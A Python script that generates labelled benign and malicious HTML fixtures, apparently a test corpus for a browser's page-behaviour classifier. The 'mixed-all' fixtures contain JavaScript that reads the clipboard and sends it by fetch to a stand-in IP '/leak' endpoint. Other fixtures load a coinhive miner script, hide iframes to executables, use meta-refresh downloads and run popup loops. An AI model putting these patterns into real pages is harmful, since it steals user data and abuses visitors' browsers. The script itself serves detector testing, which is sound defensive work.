#!/usr/bin/env python3
"""Generate a labelled page-behaviour corpus for the page AI prototype.

The HTML is harmless. Malicious families contain behaviour-shaped strings and
URLs only; no executable payload is written or run. The point is to test the
feature pipeline and held-out-family behaviour, not to reproduce real malware.
"""

from __future__ import annotations

import json
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent / "browser" / "test-web" / "page-ai" / "corpus"
VARIANTS = 8


def page(title: str, body: str) -> str:
    return f"""<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>{title}</title></head>
<body><h1>{title}</h1>{body}</body></html>
"""


def benign(family: str, index: int) -> str:
    n = index + 1
    if family == "article":
        return page(
            f"Benign article {n}",
            f"""<p>Ordinary article {n}. A link is not an automatic download.</p>
            <a href="https://example.test/setup.exe">installer link {n}</a>
            <a href="https://example.test/readme.pdf">pdf</a>""",
        )
    if family == "docs":
        return page(
            f"Benign miner documentation {n}",
            """<pre><code>new CoinHive.Anonymous
coinhive cryptonight WebAssembly worker
miner.start</code></pre>
            <p>Documentation text, not an inline script.</p>""",
        )
    if family == "app":
        return page(
            f"Benign app {n}",
            f"""<div id="app">app {n}</div>
            <script>
              const config = 'aGVsbG8=';
              eval(atob(config));
              document.write(unescape('%3Cspan%3Eready%3C/span%3E'));
            </script>
            <div style="display:none"><iframe src="/page-ai/benign-article.html"></iframe></div>""",
        )
    if family == "analytics":
        return page(
            f"Benign analytics {n}",
            f"""<p>Analytics SDK page {n}.</p>
            <div style="display:none"><iframe src="https://example.test/analytics-frame-{n}"></iframe></div>
            <script>window.dataLayer = window.dataLayer || [];</script>""",
        )
    if family == "download":
        return page(
            f"Benign download portal {n}",
            f"""<p>Choose an installer manually.</p>
            <a href="/setup-{n}.exe">download setup</a>
            <a href="/notes-{n}.txt">notes</a>""",
        )
    if family == "spa":
        return page(
            f"Benign SPA {n}",
            f"""<div id="root"></div>
            <script>
              const chunks = Array.from({{length: {10 + n}}}).map((_, i) => 'chunk-' + i);
              document.getElementById('root').textContent = chunks.join(',');
              window.addEventListener('load', () => document.title = 'Benign SPA {n}');
            </script>""",
        )
    raise ValueError(family)


def malicious(family: str, index: int) -> str:
    n = index + 1
    if family == "miner":
        return page(
            f"Miner fixture {n}",
            f"""<script>
              const minerSignal = 'new CoinHive.Anonymous miner.start';
              const engine = 'WebAssembly worker {n}';
              eval(atob('Y29uc29sZS5sb2coJ21pbmVyIHtufScp'));
            </script>""",
        )
    if family == "miner-host":
        return page(
            f"Miner host fixture {n}",
            f"""<p>Miner host reference {n}.</p>
            <script src="https://coinhive.com/lib/coinhive.min.js"></script>
            <script>const worker = 'cryptonight wasm {n}';</script>""",
        )
    if family == "auto-hidden":
        return page(
            f"Hidden executable fixture {n}",
            f"""<p>Hidden executable {n}.</p>
            <div style="display:none">
              <iframe src="/setup-{n}.exe" width="1" height="1"></iframe>
            </div>""",
        )
    if family == "auto-meta":
        return page(
            f"Meta executable fixture {n}",
            f"""<meta http-equiv="refresh" content="0;url=/setup-{n}.exe">
            <p>Meta refresh executable {n}.</p>""",
        )
    if family == "hidden-raw":
        return page(
            f"Hidden raw-IP fixture {n}",
            f"""<p>Hidden public raw IP {n}.</p>
            <div style="display:none">
              <iframe src="http://203.0.113.{10 + n}/fixture" width="1" height="1"></iframe>
            </div>""",
        )
    if family == "mixed-all":
        return page(
            f"Mixed-all fixture {n}",
            f"""<script src="https://coinhive.com/lib/coinhive.min.js"></script>
            <script>
              const miner = 'new CoinHive.Anonymous miner.start';
              eval(atob('Y29uc29sZS5sb2coJ21peGVkLWFsbCB7bn0nKQ=='));
              document.write(unescape('%3Cspan%3Eready%3C/span%3E'));
              for (let index = 0; index < {5 + n}; index += 1) {{
                try {{ window.open('about:blank', '_blank'); }} catch (error) {{}}
              }}
              try {{
                navigator.clipboard.readText()
                  .then((text) => fetch('http://203.0.113.{20 + n}/leak?d=' + encodeURIComponent(text || 'none')))
                  .catch(() => fetch('http://203.0.113.{20 + n}/leak?d=none'));
              }} catch (error) {{}}
              try {{ new WebSocket('ws://203.0.113.{40 + n}/socket'); }} catch (error) {{}}
            </script>
            <div style="display:none">
              <iframe src="/setup-{n}.exe" width="1" height="1"></iframe>
              <iframe src="http://203.0.113.{60 + n}/fixture" width="1" height="1"></iframe>
            </div>""",
        )
    if family == "mixed":
        return page(
            f"Mixed fixture {n}",
            f"""<script>
              const miner = 'new CoinHive.Anonymous miner.start';
              eval(atob('Y29uc29sZS5sb2coJ21peGVkIHtufScp'));
              document.write(unescape('%3Cspan%3Eready%3C/span%3E'));
            </script>
            <div style="display:none">
              <iframe src="/setup-{n}.exe" width="1" height="1"></iframe>
              <iframe src="http://203.0.113.{10 + n}/fixture" width="1" height="1"></iframe>
            </div>""",
        )
    if family == "popup":
        return page(
            f"Popup fixture {n}",
            f"""<script>
              for (let index = 0; index < {5 + n}; index += 1) {{
                try {{ window.open('about:blank', '_blank'); }} catch (error) {{}}
              }}
              eval(atob('Y29uc29sZS5sb2coJ3BvcHVwIHtufScp'));
            </script>""",
        )
    if family == "eval-hidden":
        return page(
            f"Eval hidden fixture {n}",
            f"""<script>
              eval(atob('Y29uc29sZS5sb2coJ2V2YWwge259Jyk='));
              document.write(unescape('%3Cspan%3E{n}%3C/span%3E'));
            </script>
            <div style="display:none"><iframe src="https://example.test/frame-{n}"></iframe></div>""",
        )
    raise ValueError(family)


def main() -> None:
    ROOT.mkdir(parents=True, exist_ok=True)
    manifest = []
    benign_families = ["article", "docs", "app", "analytics", "download", "spa"]
    malicious_families = [
        "miner",
        "miner-host",
        "auto-hidden",
        "auto-meta",
        "hidden-raw",
        "mixed",
        "mixed-all",
        "popup",
        "eval-hidden",
    ]
    for family in benign_families:
        for index in range(VARIANTS):
            name = f"benign-{family}-{index + 1}.html"
            (ROOT / name).write_text(benign(family, index), encoding="utf-8")
            manifest.append({"path": name, "label": 0, "family": f"benign-{family}"})
    for family in malicious_families:
        for index in range(VARIANTS):
            name = f"malicious-{family}-{index + 1}.html"
            (ROOT / name).write_text(malicious(family, index), encoding="utf-8")
            manifest.append({"path": name, "label": 1, "family": f"malicious-{family}"})
    (ROOT / "manifest.json").write_text(json.dumps(manifest, indent=2), encoding="utf-8")
    print(f"pages={len(manifest)} benign={sum(1 for row in manifest if row['label'] == 0)} malicious={sum(1 for row in manifest if row['label'] == 1)}")


if __name__ == "__main__":
    main()
